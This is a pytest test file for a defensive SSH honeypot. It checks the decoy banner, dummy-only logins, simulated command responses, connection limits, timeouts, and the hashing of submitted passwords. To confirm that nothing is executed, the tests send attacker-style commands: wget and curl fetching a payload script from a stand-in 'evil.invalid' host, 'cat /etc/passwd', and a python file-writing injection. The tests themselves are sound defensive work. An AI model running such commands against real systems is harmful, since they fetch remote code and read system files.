"""Tests for the Phase 2 asyncssh SSH honeypot."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import asyncssh
import pytest

from collector.schema import SentinelEvent, ServiceName
from config import SentinelSettings
from honeypots.common import HoneypotEventLogger, hash_secret
from honeypots.ssh_honeypot import FAKE_SSH_BANNER, start_ssh_honeypot


def _read_events(log_path: Path) -> list[SentinelEvent]:
    lines = log_path.read_text(encoding="utf-8").splitlines()
    return [SentinelEvent.model_validate_json(line) for line in lines if line.strip()]


@pytest.mark.anyio
async def test_ssh_banner_auth_commands_and_no_execution(tmp_path: Path) -> None:
    """Verify SSH banner, dummy-only auth, hardcoded commands, and no OS execution."""
    log_path = tmp_path / "logs" / "events.jsonl"
    settings = SentinelSettings(
        _env_file=None,
        logs_dir=tmp_path / "logs",
        ssh_honeypot_port=22220,
        ssh_session_timeout_seconds=10,
    )
    logger = HoneypotEventLogger(log_path=log_path, max_raw_input_bytes=settings.max_raw_input_bytes)
    server = await start_ssh_honeypot(settings, logger)

    marker_file = tmp_path / "should_never_exist.txt"
    secret_wrong_pw = "MyRealLeakCheckSecret999!"
    decoy = settings.dummy_accounts[0]

    try:
        # 1. Verify raw SSH protocol banner starts with fake OpenSSH banner.
        reader, writer = await asyncio.open_connection("127.0.0.1", settings.ssh_honeypot_port)
        banner_line = (await asyncio.wait_for(reader.readline(), timeout=3.0)).decode("utf-8")
        writer.close()
        await writer.wait_closed()
        assert FAKE_SSH_BANNER in banner_line

        # 2. Wrong password must fail.
        with pytest.raises(asyncssh.PermissionDenied):
            async with asyncssh.connect(
                "127.0.0.1",
                port=settings.ssh_honeypot_port,
                username=decoy.username,
                password=secret_wrong_pw,
                known_hosts=None,
            ):
                pass

        # 3. Valid dummy credentials succeed; test simulated commands & non-execution.
        async with asyncssh.connect(
            "127.0.0.1",
            port=settings.ssh_honeypot_port,
            username=decoy.username,
            password=decoy.password,
            known_hosts=None,
        ) as conn:
            res_whoami = await conn.run("whoami")
            assert res_whoami.stdout.strip() == decoy.username

            res_id = await conn.run("id")
            assert decoy.username in res_id.stdout

            res_pwd = await conn.run("pwd")
            assert res_pwd.stdout.strip() == f"/home/{decoy.username}"

            res_ls = await conn.run("ls")
            assert "deploy.sh" in res_ls.stdout

            res_uname = await conn.run("uname -a")
            assert "Linux sentinel-node-01" in res_uname.stdout

            res_passwd = await conn.run("cat /etc/passwd")
            assert "root:x:0:0:root" in res_passwd.stdout

            res_wget = await conn.run("wget http://evil.invalid/payload.sh")
            assert "unable to resolve host" in res_wget.stdout

            res_curl = await conn.run("curl http://evil.invalid/payload.sh")
            assert "Could not resolve host" in res_curl.stdout

            # Attempt OS command injection / file creation -> must NOT execute.
            res_evil = await conn.run(f'python -c "open(r\'{marker_file}\', \'w\').write(\'pwn\')"')
            assert "command not found" in res_evil.stdout

            # Oversized command (> 4096 bytes) must be truncated cleanly.
            oversized_cmd = "unknowncmd " + ("X" * 5000)
            res_big = await conn.run(oversized_cmd)
            assert "command not found" in res_big.stdout
    finally:
        server.close()
        await server.wait_closed()

    assert not marker_file.exists()

    raw_log_text = log_path.read_text(encoding="utf-8")
    assert secret_wrong_pw not in raw_log_text
    assert decoy.password not in raw_log_text

    events = _read_events(log_path)
    assert all(e.service is ServiceName.SSH for e in events)
    cowrie_events = [e.metadata.get("cowrie_event") for e in events]
    assert "cowrie.session.connect" in cowrie_events
    assert "cowrie.login.failed" in cowrie_events
    assert "cowrie.login.success" in cowrie_events
    assert "cowrie.command.input" in cowrie_events
    assert "cowrie.session.closed" in cowrie_events

    expected_len, expected_sha = hash_secret(secret_wrong_pw)
    failed_login = next(e for e in events if e.event_type == "ssh_login_failed")
    assert failed_login.metadata["password_length"] == expected_len
    assert failed_login.metadata["password_sha256"] == expected_sha

    truncated_cmds = [e for e in events if e.metadata.get("truncated") is True]
    assert len(truncated_cmds) == 1
    assert truncated_cmds[0].metadata["original_input_bytes"] > 4096


@pytest.mark.anyio
async def test_ssh_connection_limit_and_session_timeout(tmp_path: Path) -> None:
    """Verify SSH enforces max_ssh_connections and closes idle shells on timeout."""
    log_path = tmp_path / "logs" / "events.jsonl"
    settings = SentinelSettings(
        _env_file=None,
        logs_dir=tmp_path / "logs",
        ssh_honeypot_port=22221,
        max_ssh_connections=1,
        ssh_session_timeout_seconds=1,
    )
    logger = HoneypotEventLogger(log_path=log_path)
    server = await start_ssh_honeypot(settings, logger)
    decoy = settings.dummy_accounts[0]

    try:
        async with asyncssh.connect(
            "127.0.0.1",
            port=settings.ssh_honeypot_port,
            username=decoy.username,
            password=decoy.password,
            known_hosts=None,
        ) as conn1:
            # Second concurrent connection must be rejected by max_ssh_connections=1.
            with pytest.raises((asyncssh.Error, OSError)):
                async with asyncssh.connect(
                    "127.0.0.1",
                    port=settings.ssh_honeypot_port,
                    username=decoy.username,
                    password=decoy.password,
                    known_hosts=None,
                ):
                    pass

            # Interactive shell must time out after ssh_session_timeout_seconds=1.
            async with conn1.create_process() as proc:
                out = await asyncio.wait_for(proc.stdout.read(), timeout=4.0)
                assert "Session timed out." in out
    finally:
        server.close()
        await server.wait_closed()

    events = _read_events(log_path)
    assert any(
        e.metadata.get("cowrie_event") == "cowrie.session.rejected" for e in events
    )
